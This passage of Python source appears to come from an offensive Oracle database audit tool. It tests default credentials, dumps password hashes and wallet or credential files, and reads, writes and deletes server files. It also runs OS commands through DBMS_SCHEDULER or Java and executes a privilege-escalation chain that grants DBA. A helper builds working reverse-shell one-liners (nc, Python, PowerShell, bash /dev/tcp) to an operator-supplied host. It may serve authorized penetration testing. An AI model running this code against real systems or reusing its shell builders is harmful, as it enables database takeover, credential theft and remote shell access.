                    current_schema = str(context.get("current_schema") or context.get("session_user") or "")
                    current_matches = [
                        row
                        for row in table_rows
                        if str(row.get("owner") or row.get("schema_name") or "") == current_schema
                    ]
                    if current_matches:
                        table_rows = current_matches
                    if len(table_rows) > 1:
                        data["error"] = "ambiguous table owner; specify --schema"
                        table_rows = []
                if table_rows:
                    target_schema = target_schema or str(
                        table_rows[0].get("owner") or table_rows[0].get("schema_name") or ""
                    )
                    target_table = target_table or str(table_rows[0].get("table_name") or "")
            if target_schema and target_table:
                if discover_deadline is not None and time.monotonic() >= discover_deadline:
                    _mark_discover_partial("discovery budget reached")
                elif discover:
                    _read_discovery_table(target_schema, target_table, limit)
                else:
                    rows = list(client.dump_table(target_schema, target_table, limit=limit))
                    data["rows"] = [{"schema": target_schema, "table": target_table, "row": row} for row in rows]
            else:
                data["error"] = (
                    data.get("error") or "--dump requires --schema and --table or at least one visible table"
                )
    query_streamed = False
    if query:
        with (
            collector.source_attempt("oracle.query_rows", scope="explicit_query_result_stream")
            if collector is not None
            else nullcontext() as query_evidence
        ):
            query_stream = getattr(client, "iter_query_rows", None)
            if discover and callable(query_stream):
                query_streamed = True
                data["query_rows"] = SpoolingRecords()
                query_rows = None
                index = 0
                preview_limit = dump_limit or 200
                try:
                    query_rows = iter(query_stream(query, deadline=discover_deadline))
                    while True:
                        if discover_deadline is not None and time.monotonic() >= discover_deadline:
                            raise OracleReadBudgetError("discover_time")
                        try:
                            row = _next_discovery_item(query_rows)
                        except StopIteration:
                            if query_evidence is not None:
                                query_evidence.accept()
                            break
                        if index < preview_limit:
                            data["query_rows"].append(row)
                        if collector is not None and not collector.add(f"query_rows[{index}]", row):
                            _mark_discover_partial(
                                "discover_time" if time.monotonic() >= collector.deadline else "source_scan_incomplete"
                            )
                            break
                        index += 1
                except OracleReadBudgetError as exc:
                    _mark_discover_partial(str(exc))
                except NestedSchedulerCancelled:
                    raise
                except Exception as exc:
                    if query_evidence is not None and "ORA-01031" in str(exc):
                        query_evidence.status = 403
                    _mark_discover_partial(
                        "query: access_denied"
                        if query_evidence is not None and query_evidence.status == 403
                        else "query: read failed"
                    )
                    data["error"] = data.get("error") or normalize_oracle_error(exc)
                finally:
                    close = getattr(query_rows, "close", None)
                    if callable(close):
                        try:
                            close()
                        except Exception as exc:
                            _mark_discover_partial("query: cleanup failed")
                            data["error"] = data.get("error") or normalize_oracle_error(exc)
            else:
                data["query_rows"] = client.query(query, limit=dump_limit or 200)
                if query_evidence is not None:
                    query_evidence.accept()
    if collector is not None:
        from .discover_stored import discover as discover_stored

        checkpoint = getattr(collector, "checkpoint_inventory", None)
        if callable(checkpoint):
            checkpoint(data)
        before = collector.partial_events
        discover_stored(
            client,
            collector,
            database=context.get("con_name") or context.get("db_name"),
            schema=schema,
            table=table,
            query=query,
        )
        if collector.partial_events != before:
            data["discover_partial"] = True
            data["discover_reasons"].append("stored source/job metadata incomplete")
    if privesc_check or privesc_chain:
        findings = read_capability("can_privesc_check", "configured privilege-check SQL suite", client.check_privesc)
        data["privesc_findings"] = findings
        if privesc_chain:
            data["privesc_chain"] = _build_privesc_chain(findings)
            data["privesc_chain_executed"] = _execute_privesc_chain(client, data["privesc_chain"])
    if exec_cmd or reverse_shell:
        command = exec_cmd or _reverse_shell_command(reverse_shell or "", reverse_shell_type)
        data["exec_result"] = _run_oracle_exec(client, command, exec_method)
    file_results: list[dict[str, Any]] = []
    if os_read:
        file_results.append({"action": "read", "path": os_read, **client.os_read(os_read, fs_mode=fs_mode)})
    if os_write:
        local_path, remote_path = _split_path_pair(os_write)
        try:
            content = Path(local_path).read_text(encoding="utf-8")
            file_results.append(
                {
                    "action": "write",
                    "path": remote_path,
                    "local_path": local_path,
                    **client.os_write(remote_path, content, fs_mode=fs_mode),
                }
            )
        except Exception as exc:
            file_results.append(
                {"action": "write", "path": remote_path, "local_path": local_path, "ok": False, "error": str(exc)}
            )
    if download:
        remote_path, local_path = _split_path_pair(download)
        result = _download_oracle_file(client, remote_path, local_path, fs_mode=fs_mode)
        file_results.append({"action": "download", "path": remote_path, "local_path": local_path, **result})
    if delete:
        file_results.append({"action": "delete", "path": delete, **client.os_delete(delete, fs_mode=fs_mode)})
    data["file_results"] = file_results
    if wallet_search:
        artifacts = client.wallet_artifacts()
        data["wallet_findings"] = artifacts or [
            item
            for item in client.sensitive_scan()
            if "WALLET" in json.dumps(item).upper() or "CREDENTIAL" in json.dumps(item).upper()
        ]
    if hashes:
        data["hashes"] = read_capability("can_read_hashes", "SYS.USER$.SPARE4", client.password_hashes)
        data["password_hash_metadata"] = getattr(client, "password_hash_metadata", [])
    if sensitive_scan:
        data["sensitive_findings"] = client.sensitive_scan()
    if dblink_check:
        data["db_links"] = read_capability("can_list_dblinks", "visible database links", client.db_links)

    data["server_version"] = banner.get("version")
    data["banner"] = banner.get("banner")
    data["cdb_name"] = context.get("cdb_name")
    data["con_name"] = context.get("con_name")
    if collector is not None:
        if data["query_rows"] and not query_streamed:
            collector.add("query_rows", data["query_rows"])
        if not data.get("discover_unavailable") and not data.get("discover_partial"):
            collector.mark_accessible_source()
        result = collector.result()
        if data.get("discover_unavailable") and not data.get("discover_partial") and not result.get("findings"):
            result["status"] = "unavailable"
            result["partial_reasons"].append("no_readable_table")
        data["content_discovery"] = result
    return data


def _download_oracle_file(
    client: OracleAuditClient,
    remote_path: str,
    local_path: str,
    *,
    fs_mode: str,
    chunk_size: int = 30000,
    max_chunks: int = 4096,
) -> dict[str, Any]:
    target = Path(local_path)
    target.parent.mkdir(parents=True, exist_ok=True)
    resume_offset = target.stat().st_size if target.exists() else 0
    bytes_written = resume_offset
    mode = "a" if resume_offset else "w"
    chunks = 0
    error: str | None = None
    finished = False
    with target.open(mode, encoding="utf-8") as fh:
        while chunks < max_chunks:
            if fs_mode in {"auto", "directory"}:
                try:
                    chunk = client._read_directory_file_chunk(remote_path, offset=bytes_written, amount=chunk_size)
                except Exception:
                    if fs_mode == "directory":
                        raise
                    chunk = client.scheduler_read_file(remote_path, max_bytes=chunk_size, offset=bytes_written)
            else:
                chunk = client.scheduler_read_file(remote_path, max_bytes=chunk_size, offset=bytes_written)
            if not chunk.get("ok"):
                if bytes_written > resume_offset:
                    error = str(chunk.get("error") or "download failed")
                    break
                return {
                    "method": chunk.get("method") or "chunked_download",
                    "ok": False,
                    "downloaded_to": str(target),
                    "bytes": bytes_written,
                    "resume_offset": resume_offset,
                    "error": chunk.get("error") or "download failed",
                }
            data = str(chunk.get("data") or "")
            if not data:
                finished = True
                break
            fh.write(data)
            bytes_written += len(data.encode("utf-8"))
            chunks += 1
            if len(data.encode("utf-8")) < chunk_size:
                finished = True
                break
    if not finished and error is None:
        error = "download chunk limit reached before EOF"
    return {
        "method": "chunked_download",
        "ok": finished and error is None,
        "partial": not finished,
        "downloaded_to": str(target),
        "bytes": bytes_written,
        "resume_offset": resume_offset,
        "resumed": resume_offset > 0,
        "chunks": chunks,
        "error": error,
    }


def _reverse_shell_command(target: str, style: str) -> str:
    host, _, port = str(target).partition(":")
    if not host or not port:
        return ""
    if style == "nc":
        return f"nc {host} {port} -e /bin/sh"
    if style == "python":
        return f'python3 -c \'import os,pty,socket;s=socket.socket();s.connect(("{host}",{port}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")\''
    if style == "powershell":
        return f"powershell -nop -w hidden -c \"$c=New-Object Net.Sockets.TCPClient('{host}',{port})\""
    return f"bash -c 'bash -i >& /dev/tcp/{host}/{port} 0>&1'"


def _split_path_pair(value: str) -> tuple[str, str]:
    left, sep, right = str(value or "").partition(":")
    if not sep or not left or not right:
        raise ValueError("expected local:remote or remote:local path pair")
    return left, right


def _build_privesc_chain(findings: list[dict[str, Any]]) -> list[dict[str, Any]]:
    positive_titles = {
        str(item.get("title") or ""): item
        for item in findings
        if item.get("result") is True and item.get("severity") in {"CRITICAL", "HIGH", "MEDIUM"}
    }
    chain: list[dict[str, Any]] = []
    if any("DBA/SYSDBA" in title or title == "DBA role granted" for title in positive_titles):
        chain.append(
            {
                "severity": "CRITICAL",
                "path": "direct_dba",
                "description": "Current session already has DBA/SYSDBA-equivalent privileges.",
                "actionable": True,
            }
        )
    if any("DBMS_SCHEDULER" in title or "CREATE JOB" in title for title in positive_titles):
        chain.append(
            {
                "severity": "HIGH",
                "path": "scheduler_rce",
                "description": "CREATE JOB/DBMS_SCHEDULER privileges can be used for explicit --exec-method scheduler checks.",
                "actionable": True,
            }
        )
    if any("Java execution" in title for title in positive_titles):
        chain.append(
            {
                "severity": "HIGH",
                "path": "java_rce",
                "description": "Java execution privileges can be used for explicit --exec-method java checks.",
                "actionable": True,
            }
        )
    if any("Directory read/write" in title for title in positive_titles):
        chain.append(
            {
                "severity": "HIGH",
                "path": "directory_file_ops",
                "description": "Directory/table privileges can enable server-side --os-read/--os-write/--download/--delete paths.",
                "actionable": True,
            }
        )
    if any("SELECT ANY DICTIONARY" in title for title in positive_titles):
        chain.append(
            {
                "severity": "HIGH",
                "path": "dictionary_hashes",
                "description": "Dictionary access can expose password hashes and DB link metadata.",
                "actionable": True,
            }
        )
    return chain


def _execute_privesc_chain(client: OracleAuditClient, chain: list[dict[str, Any]]) -> list[dict[str, Any]]:
    executed: list[dict[str, Any]] = []
    context: dict[str, Any] = {}
    try:
        context = client.current_context()
    except Exception:
        context = {}
    current_user = str(context.get("session_user") or context.get("current_schema") or "").upper()
    for item in chain:
        path = str(item.get("path") or "")
        if path == "direct_dba":
            executed.append({"path": path, "ok": True, "evidence": "current session already has DBA/SYSDBA path"})
        elif path == "scheduler_rce":
            result = client.scheduler_exec("echo redposture-privesc-chain-ok", capture_output=True)
            executed.append({"path": path, "ok": bool(result.get("ok")), "result": result})
        elif path == "java_rce":
            result = client.java_exec("echo redposture-privesc-chain-ok")
            executed.append({"path": path, "ok": bool(result.get("ok")), "result": result})
        elif path == "directory_file_ops":
            marker = f"rp_chain_{int(time.time())}.txt"
            write = client.os_write(marker, "redposture-privesc-chain-ok\n")
            read = client.os_read(marker)
            cleanup = client.os_delete(marker)
            executed.append(
                {
                    "path": path,
                    "ok": bool(write.get("ok") and read.get("ok")),
                    "write": write,
                    "read": read,
                    "cleanup_ok": cleanup.get("ok"),
                }
            )
        elif path == "dictionary_hashes":
            rows = client.password_hashes()
            executed.append({"path": path, "ok": bool(rows), "rows": rows[:10]})
    if current_user:
        for proc in ("SYS.REDPOSTURE_GRANT_DBA", "SYSTEM.REDPOSTURE_GRANT_DBA"):
            try:
                client.execute(f"begin {proc}(:target_user); end;", {"target_user": current_user})
                findings = client.check_privesc()
                dba = any(
                    item.get("result") is True
                    and str(item.get("title") or "") in {"DBA/SYSDBA capability", "DBA role granted"}
                    for item in findings
                )
                executed.append(
                    {"path": "controlled_dba_grant", "procedure": proc, "ok": dba, "target_user": current_user}
                )
                if dba:
                    break
            except Exception as exc:
                executed.append(
                    {
                        "path": "controlled_dba_grant",
                        "procedure": proc,
                        "ok": False,
                        "target_user": current_user,
                        "error": normalize_oracle_error(exc),
                    }
                )
    return executed


def _run_oracle_exec(client: OracleAuditClient, command: str, method: str) -> dict[str, Any]:
    methods = ["scheduler", "java"] if method == "auto" else [method]
    errors: list[dict[str, str]] = []
    for candidate in methods:
        try:
            if candidate == "scheduler":
                token = secrets.token_hex(6)
                wrapped = build_capture_command(command, token, max_bytes=8192)
                result = client.scheduler_exec(wrapped, capture_output=True)
                if result.get("ok"):
                    if result.get("output_available") and isinstance(result.get("output"), str):
                        all_lines = result["output"].splitlines()
                        start = next(
                            (index for index, line in enumerate(all_lines) if line.startswith(f"RP:{token}:STATUS:")),
                            -1,
                        )
                        end = next((index for index, line in enumerate(all_lines) if line == f"RP:{token}:END"), -1)
                        if start >= 0 and end >= start:
                            try:
                                capture = parse_capture_lines(all_lines[start : end + 1], token, max_bytes=8192)
                            except ValueError as exc:
                                result.update(
                                    {
                                        "output": None,
                                        "output_available": False,
                                        "capture_error": str(exc),
                                        "outcome_unknown": True,
                                    }
                                )
                            else:
                                result.update(
                                    {
                                        "output": "\n".join(result_text_lines(capture)),
                                        "exit_code": capture.exit_code,
                                        "ok": capture.exit_code == 0,
                                        "error": f"exit code {capture.exit_code}" if capture.exit_code != 0 else None,
                                        "output_truncated": capture.truncated,
                                        **(
                                            {"stdout_base64": base64.b64encode(capture.stdout).decode("ascii")}
                                            if is_binary(capture.stdout)
                                            else {}
                                        ),
                                        **(
                                            {"stderr_base64": base64.b64encode(capture.stderr).decode("ascii")}
                                            if is_binary(capture.stderr)
                                            else {}
                                        ),
                                    }
                                )
                        else:
                            result.update(
                                {
                                    "output": None,
                                    "output_available": False,
                                    "capture_error": "incomplete capture response",
                                    "outcome_unknown": True,
                                }
                            )
                    else:
                        result["outcome_unknown"] = True
            elif candidate == "java":
                result = client.java_exec(command)
            elif candidate == "external-table":
                result = client.external_table_exec(command)
            elif candidate == "dbms-cloud":
                result = client.dbms_cloud_exec(command)
            else:
                result = {"ok": False, "error": f"unknown exec method {candidate}"}
            enriched = {"method": candidate, "command": command, **result}
            if candidate == "scheduler":
                if enriched.get("ok") or "exit_code" in result:
                    return enriched
                error_text = str(enriched.get("error") or "").lower()
                denied = any(
                    marker in error_text
                    for marker in ("scheduler denied", "insufficient privileges", "ora-27486", "ora-01031")
                )
                if not denied:
                    enriched["outcome_unknown"] = True
                    return enriched
            if enriched.get("ok"):
                if errors:
                    enriched["fallback_errors"] = errors
                return enriched
            errors.append({"method": candidate, "error": str(enriched.get("error") or "execution failed")})
        except Exception as exc:
            if candidate == "scheduler":
                return {
                    "method": candidate,
                    "command": command,
                    "ok": False,
                    "output": None,
                    "output_available": False,
                    "outcome_unknown": True,
                    "error": normalize_oracle_error(exc),
                }
            errors.append({"method": candidate, "error": normalize_oracle_error(exc)})
    return {
        "method": method,
        "command": command,
        "ok": False,
        "output": None,
        "output_available": False,
        "error": errors[-1]["error"] if errors else "execution failed",
        "attempts": errors,
    }


def _selected_listener_auth_required(
    rows: list[dict[str, Any]],
    *,
    protocol: str,
    service: str | None,
    sid: str | None,
) -> bool | None:
    """Retain only the selected descriptor's completed authentication policy."""
    for row in rows:
        if (row.get("protocol"), row.get("service"), row.get("sid")) == (protocol, service, sid):
            value = row.get("auth_required")
            return value if isinstance(value, bool) else None
    return None


def _cancelled_oracle_record(
    record: dict[str, Any],
    reason: str,
    phase: str,
    *,
    selected: dict[str, Any] | None,
    credential_candidates: list[dict[str, Any]],
    credential_attempts: list[dict[str, Any]],
    listener_reachable: bool,
    selected_protocol: str,
    selected_service: str | None,
    selected_sid: str | None,
    started: float,
) -> dict[str, Any]:
    first = credential_candidates[0] if credential_candidates else {}
    record.update(
        {
            "is_oracle": listener_reachable or selected is not None,
            "status": ("weak_default_creds" if selected.get("default") else "valid_credentials")
            if selected is not None
            else "auth_required"
            if listener_reachable
            else "fail",
            "auth_required": True
            if selected is not None
            else _selected_listener_auth_required(
                record.get("listener_targets") or [],
                protocol=selected_protocol,
                service=selected_service,
                sid=selected_sid,
            ),
            "transport_mode": selected_protocol,
            "tls_supported": selected_protocol == "tcps",
            "connect_service": selected_service,
            "connect_sid": selected_sid,
            "provided_credentials": bool(credential_candidates),
            "provided_username": (selected or first).get("username"),
            "provided_password": (selected or first).get("password"),
            "effective_username": selected.get("username") if selected else None,
            "defcreds_enabled": any(bool(item.get("default")) for item in credential_candidates),
            "credential_attempts": credential_attempts,
            "credential_verification_status": "stopped",
            "timestamp": utc_now_iso(),
            "elapsed_ms": int((time.monotonic() - started) * 1000),
            "error": reason,
            "partial": True,
            "cancelled": True,
            "cancelled_phase": phase,
            "operational_failure": True,
        }
    )
    return record


def _audit_oracle_host(
    host: str,
    port: int,
    timeout: float,
    retries: int,
    *,
    protocol: str,
    service: str | None,
    sid: str | None,
    service_list: str | None = None,
    sid_list: str | None = None,
    wallet: str | None,
    ssl_server_dn: str | None,
    insecure: bool,
    credential_candidates: list[dict[str, Any]],
    as_sysdba: bool,
    listener_dump: bool = False,
    nne_check: bool = False,
    show_pdbs: bool,
    show_users: bool,
    show_roles: bool,
    show_privs: bool,
    show_schemas: bool,
    show_tables: bool,
    schema: str | None,
    table: str | None,
    dump_rows: bool,
    dump_limit: int | None,
    query: str | None,
    privesc_check: bool,
    privesc_chain: bool,
    exec_cmd: str | None,
    exec_method: str,
    reverse_shell: str | None,
    reverse_shell_type: str,
    fs_mode: str = "auto",
    os_read: str | None,
    os_write: str | None,
    download: str | None,
    delete: str | None,
    wallet_search: bool,
    hashes: bool,
    sensitive_scan: bool,
    dblink_check: bool,
    probe_state: dict[str, Any] | None = None,
    discover: bool = False,
    discover_time: float | None = None,
    discover_max_bytes: int | None = None,
    discovery_started_at: float | None = None,
    discover_implicit_dump: bool = False,
    discover_ctx: Any | None = None,
) -> dict[str, Any]:
    attempts = max(1, int(retries) + 1)
    last_error: str | None = None
    selected_protocol = protocol
    selected_service = service
    selected_sid = sid
    record = _base_record(host, port, service=service, sid=sid, protocol=protocol)
    started = time.monotonic()
    protocol_candidates = _protocols(protocol, port)
    target_candidates = _target_candidates(service, sid, service_list, sid_list)
    if target_candidates:
        selected_service = target_candidates[0].get("service")
        selected_sid = target_candidates[0].get("sid")
        record["connect_service"] = selected_service
        record["connect_sid"] = selected_sid
    record["service_candidates"] = [item.get("service") for item in target_candidates if item.get("service")]
    record["sid_candidates"] = [item.get("sid") for item in target_candidates if item.get("sid")]

    for attempt in range(attempts):
        client: OracleAuditClient | None = None
        active_client: OracleAuditClient | None = None
        active_client_owned = False
        selected_client_handoff: list[tuple[dict[str, Any], OracleAuditClient]] = []
        verified_context: dict[str, Any] | None = None
        try:
            probe_errors: list[str] = []
            cached_probe = probe_state.get("oracle_detection") if probe_state is not None else None
            listener_targets: list[dict[str, Any]]
            listener_reachable: bool
            auth_target: bool
            auth_probes: list[dict[str, Any]]
            if isinstance(cached_probe, dict):
                listener_targets = list(cached_probe["listener_targets"])
                listener_reachable = bool(cached_probe["listener_reachable"])
                selected_protocol = str(cached_probe["protocol"])
                selected_service = cached_probe["service"]
                selected_sid = cached_probe["sid"]
                auth_target = bool(cached_probe["auth_target"])
                auth_probes = list(cached_probe["auth_probes"])
                record["listener_dump"] = cached_probe.get("listener_dump")
                record["listener_restricted"] = cached_probe.get("listener_restricted")
                record["listener_password_protected"] = cached_probe.get("listener_password_protected")
            else:
                listener_targets = []
                listener_reachable = False
                status_response: dict[str, Any] | None = None
                for proto in protocol_candidates:
                    response = tns_listener_command(
                        host, port, "status", timeout=min(float(timeout), 1.0), protocol=proto, insecure=insecure
                    )
                    if _status_confirms_oracle(response):
                        status_response = response
                        selected_protocol = proto
                        listener_reachable = True
                        break
                    if response.get("error"):
                        probe_errors.append(str(response["error"]))
                if status_response is not None:
                    advertised = parse_listener_dump(status_response)
                    record["listener_restricted"] = bool(status_response.get("listener_restricted"))
                    record["listener_password_protected"] = bool(status_response.get("listener_password_protected"))
                    if not any((service, sid, service_list, sid_list)):
                        discovered = _target_candidates(
                            None,
                            None,
                            ",".join(advertised["services"]),
                            ",".join(advertised["sids"]),
                        )
                        ordered_candidates: list[dict[str, str | None]] = []
                        seen_candidates: set[tuple[str | None, str | None]] = set()
                        for item in (*discovered, *target_candidates):
                            key = (item.get("service"), item.get("sid"))
                            if key not in seen_candidates:
                                seen_candidates.add(key)
                                ordered_candidates.append(item)
                        target_candidates = ordered_candidates
                    if not (
                        (advertised["listener_restricted"] or advertised["listener_password_protected"])
                        and not any((service, sid, service_list, sid_list))
                    ):
                        listener_targets = _probe_listener_targets(
                            host,
                            port,
                            timeout,
                            protocol_candidates=[selected_protocol],
                            target_candidates=target_candidates,
                            wallet=wallet,
                            ssl_server_dn=ssl_server_dn,
                            insecure=insecure,
                            stop_on_available=len(target_candidates) == 1,
                        )
                elif target_candidates:
                    # STATUS may be blocked. One known descriptor per transport
                    # can still prove a listener via a bounded TNS frame. A
                    # foreign HTTP endpoint can otherwise hold the full driver
                    # beyond the detect timeout after STATUS fails.
                    descriptor = target_candidates[0]
                    verified_protocols = [
                        proto
                        for proto in protocol_candidates
                        if (proto == "tcps" and wallet)
                        or tns_service_fingerprint(
                            host,
                            port,
                            service=descriptor.get("service"),
                            sid=descriptor.get("sid"),
                            timeout=min(float(timeout), 1.0),
                            protocol=proto,
                            insecure=insecure,
                        )
                    ]
                    if verified_protocols:
                        listener_targets = _probe_listener_targets(
                            host,
                            port,
                            timeout,
                            protocol_candidates=verified_protocols,
                            target_candidates=target_candidates[:1],
                            wallet=wallet,
                            ssl_server_dn=ssl_server_dn,
                            insecure=insecure,
                            stop_on_available=True,
                        )
                    listener_reachable = _listener_probe_is_oracle(listener_targets)
                    if listener_reachable and len(target_candidates) > 1:
                        confirmed_probe = next(
                            row
                            for row in listener_targets
                            if row.get("status") in {"accepted", "available", "restricted", "unknown"}
                        )
                        selected_protocol = str(confirmed_probe.get("protocol") or protocol_candidates[0])
                        listener_targets.extend(
                            _probe_listener_targets(
                                host,
                                port,
                                timeout,
                                protocol_candidates=[selected_protocol],
                                target_candidates=target_candidates[1:],
                                wallet=wallet,
                                ssl_server_dn=ssl_server_dn,
                                insecure=insecure,
                                stop_on_available=False,
                            )
                        )
                auth_probes = [
                    row for row in listener_targets if row.get("status") in {"accepted", "available", "restricted"}
                ]
                auth_target = bool(auth_probes)
                if auth_probes:
                    selected_probe = auth_probes[0]
                    selected_protocol = str(selected_probe.get("protocol") or selected_protocol)
                    selected_service = selected_probe.get("service")
                    selected_sid = selected_probe.get("sid")
                if listener_dump and listener_reachable:
                    record["listener_dump"] = _probe_listener_dump(
                        host,
                        port,
                        min(float(timeout), 1.5),
                        protocol=selected_protocol,
                        insecure=insecure,
                        status_response=status_response,
                    )
                if probe_state is not None and listener_reachable:
                    probe_state["oracle_detection"] = {
                        "listener_targets": listener_targets,
                        "listener_reachable": listener_reachable,
                        "protocol": selected_protocol,
                        "service": selected_service,
                        "sid": selected_sid,
                        "auth_target": auth_target,
                        "auth_probes": auth_probes,
                        "listener_dump": record["listener_dump"],
                        "listener_restricted": record["listener_restricted"],
                        "listener_password_protected": record["listener_password_protected"],
                    }
            record["listener_targets"] = listener_targets
            record["listener_services"] = [
                row
                for row in listener_targets
                if row.get("service") and row.get("status") in {"accepted", "available", "restricted"}
            ]
            record["listener_sids"] = [
                row
                for row in listener_targets
                if row.get("sid") and row.get("status") in {"accepted", "available", "restricted"}
            ]
            record["service_candidates"] = [item.get("service") for item in target_candidates if item.get("service")]
            record["sid_candidates"] = [item.get("sid") for item in target_candidates if item.get("sid")]
            if nne_check:
                tcp_available = any(
                    row.get("protocol") == "tcp" and row.get("status") in {"accepted", "available", "restricted"}
                    for row in listener_targets
                )
                tcps_available = any(
                    row.get("protocol") == "tcps" and row.get("status") in {"accepted", "available", "restricted"}
                    for row in listener_targets
                )
                record["nne_check"] = classify_nne_policy(
                    tcp_available=tcp_available,
                    tcps_available=tcps_available,
                    banners=[],
                )
            auth_required = listener_reachable
            credential_attempts: list[dict[str, Any]] = []
            selected_credential: dict[str, Any] | None = None
            status = "auth_required" if auth_required else "fail"
            active_client = client
            active_client_owned = False
            terminal_status: str | None = None

            if credential_candidates and auth_target:
                selected_credential = None
                credential_attempts = []
                last_auth_error: str | None = None
                for candidate in auth_probes:
                    proto = str(candidate.get("protocol") or selected_protocol)
                    candidate_service = candidate.get("service")
                    candidate_sid = candidate.get("sid")
                    credential, attempts_for_candidate, terminal = _try_credentials(
                        host,
                        port,
                        timeout,
                        protocol=proto,
                        service=candidate_service,
                        sid=candidate_sid,
                        wallet=wallet,
                        ssl_server_dn=ssl_server_dn,
                        insecure=insecure,
                        as_sysdba=as_sysdba,
                        credential_candidates=credential_candidates,
                        selected_client_handoff=selected_client_handoff,
                    )
                    for auth_attempt in attempts_for_candidate:
                        auth_attempt.setdefault("protocol", proto)
                        auth_attempt.setdefault("service", candidate_service)
                        auth_attempt.setdefault("sid", candidate_sid)
                        last_auth_error = str(auth_attempt.get("error") or last_auth_error or "")
                    credential_attempts.extend(attempts_for_candidate)
                    if terminal is not None:
                        terminal_status = terminal
                    if credential is not None:
                        selected_protocol = proto
                        selected_service = candidate_service
                        selected_sid = candidate_sid
                        selected_credential = credential
                        break
                    if terminal == "cancelled":
                        break
                if terminal_status == "cancelled":
                    reason = next(
                        str(item["cancelled_reason"])
                        for item in reversed(credential_attempts)
                        if item.get("cancelled_reason")
                    )
                    return _cancelled_oracle_record(
                        record,
                        reason,
                        "auth_metadata" if selected_credential else "auth",
                        selected=selected_credential,
                        credential_candidates=credential_candidates,
                        credential_attempts=credential_attempts,
                        listener_reachable=listener_reachable,
                        selected_protocol=selected_protocol,
                        selected_service=selected_service,
                        selected_sid=selected_sid,
                        started=started,
                    )
                if selected_credential is not None:
                    if selected_client_handoff:
                        proof, retained = selected_client_handoff.pop(0)
                        if proof is selected_credential:
                            active_client = retained
                            active_client_owned = True
                            # This is the same read the collector normally starts
                            # with. It verifies the retained session is usable
                            # before any action/data request is attempted.
                            try:
                                verified_context = _retained_oracle_context(active_client, timeout)
                            except NestedSchedulerCancelled as exc:
                                return _cancelled_oracle_record(
                                    record,
                                    str(exc).strip() or "cancelled",
                                    "retained_preflight",
                                    selected=selected_credential,
                                    credential_candidates=credential_candidates,
                                    credential_attempts=credential_attempts,
                                    listener_reachable=listener_reachable,
                                    selected_protocol=selected_protocol,
                                    selected_service=selected_service,
                                    selected_sid=selected_sid,
                                    started=started,
                                )
                            except Exception:
                                close_quietly(active_client)
                                active_client = None
                                active_client_owned = False
                        else:
                            close_quietly(retained)
                    if active_client is None:
                        # A closed/stale handoff or a legacy auth override gets
                        # the same fresh connection used before this optimization.
                        # No data or action has run, and none is replayed.
                        try:
                            active_client = _open_client(
                                host,
                                port,
                                service=selected_service,
                                sid=selected_sid,
                                protocol=selected_protocol,
                                timeout=timeout,
                                wallet=wallet,
                                ssl_server_dn=ssl_server_dn,
                                insecure=insecure,
                                username=str(selected_credential.get("username") or ""),
                                password=None
                                if selected_credential.get("password") is None
                                else str(selected_credential.get("password")),
                                as_sysdba=as_sysdba,
                            )
                        except NestedSchedulerCancelled as exc:
                            return _cancelled_oracle_record(
                                record,
                                str(exc).strip() or "cancelled",
                                "fresh_login",
                                selected=selected_credential,
                                credential_candidates=credential_candidates,
                                credential_attempts=credential_attempts,
                                listener_reachable=listener_reachable,
                                selected_protocol=selected_protocol,
                                selected_service=selected_service,
                                selected_sid=selected_sid,
                                started=started,
                            )
                    active_client_owned = True
                    status = "weak_default_creds" if selected_credential.get("default") else "valid_credentials"
                    auth_required = True
                elif terminal_status:
                    status = terminal_status
                elif credential_attempts and all(
                    item.get("credential_state") == "invalid" for item in credential_attempts
                ):
                    status = "invalid_credentials"
                else:
                    status = "auth_required"
                    if any(item.get("credential_state") == "unverified" for item in credential_attempts):
                        record["credential_verification_status"] = "inconclusive"
                        if any(
                            _is_transient_oracle_connect_error(str(item.get("error") or ""))
                            for item in credential_attempts
                        ):
                            record["operational_failure"] = True
            elif credential_candidates:
                record["credential_verification_status"] = "unavailable"
                probe_errors.append("Oracle service/SID not confirmed; credentials were not attempted")

            if active_client is None and not credential_candidates:
                if not listener_reachable:
                    record.update(
                        {
                            "is_oracle": False,
                            "status": "fail",
                            "auth_required": None,
                            "transport_mode": selected_protocol,
                            "connect_service": selected_service,
                            "connect_sid": selected_sid,
                            "error": probe_errors[-1] if probe_errors else "connection failed",
                        }
                    )
                    return record
                selected_policy = _selected_listener_auth_required(
                    listener_targets,
                    protocol=selected_protocol,
                    service=selected_service,
                    sid=selected_sid,
                )
                record.update(
                    {
                        "is_oracle": True,
                        "status": "auth_required",
                        "auth_required": selected_policy,
                        "transport_mode": selected_protocol,
                        "connect_service": selected_service,
                        "connect_sid": selected_sid,
                        "error": probe_errors[-1]
                        if probe_errors
                        else "authentication required"
                        if selected_policy is True
                        else None,
                    }
                )
                return record
            if active_client is None:
                # Credential-driver failures are not sufficient service
                # evidence.  In particular DPY-4011 is emitted for a generic
                # peer/network close, so preserve the inconclusive/non-Oracle
                # result unless a TNS probe or listener command proved Oracle.
                if not listener_reachable:
                    record.update(
                        {
                            "is_oracle": False,
                            "status": "fail",
                            "auth_required": None,
                            "transport_mode": selected_protocol,
                            "connect_service": selected_service,
                            "connect_sid": selected_sid,
                            "credential_attempts": credential_attempts,
                            "error": last_auth_error
                            if "last_auth_error" in locals() and last_auth_error
                            else (probe_errors[-1] if probe_errors else "Oracle/TNS evidence not observed"),
                        }
                    )
                    return record
                record.update(
                    {
                        "is_oracle": True,
                        "status": status,
                        "auth_required": True,
                        "transport_mode": selected_protocol,
                        "connect_service": selected_service,
                        "connect_sid": selected_sid,
                        "credential_attempts": credential_attempts,
                        "error": last_auth_error
                        if "last_auth_error" in locals() and last_auth_error
                        else (probe_errors[-1] if probe_errors else "authentication required"),
                    }
                )
                return record

            record.update(
                {
                    "is_oracle": True,
                    "status": status,
                    "auth_required": auth_required,
                    "transport_mode": selected_protocol,
                    "tls_supported": selected_protocol == "tcps",
                    "connect_service": selected_service,
                    "connect_sid": selected_sid,
                    "provided_credentials": bool(credential_candidates),
                    "provided_username": selected_credential.get("username")
                    if selected_credential
                    else (credential_candidates[0].get("username") if credential_candidates else None),
                    "provided_password": selected_credential.get("password")
                    if selected_credential
                    else (credential_candidates[0].get("password") if credential_candidates else None),
                    "effective_username": selected_credential.get("username") if selected_credential else None,
                    "defcreds_enabled": any(bool(item.get("default")) for item in credential_candidates),
                    "credential_attempts": credential_attempts,
                }
            )
            collection_options: dict[str, Any] = (
                {"verified_context": verified_context} if verified_context is not None else {}
            )
            partial_state: dict[str, Any] = {}
            try:
                data = _collect_oracle_data(
                    active_client,
                    **collection_options,
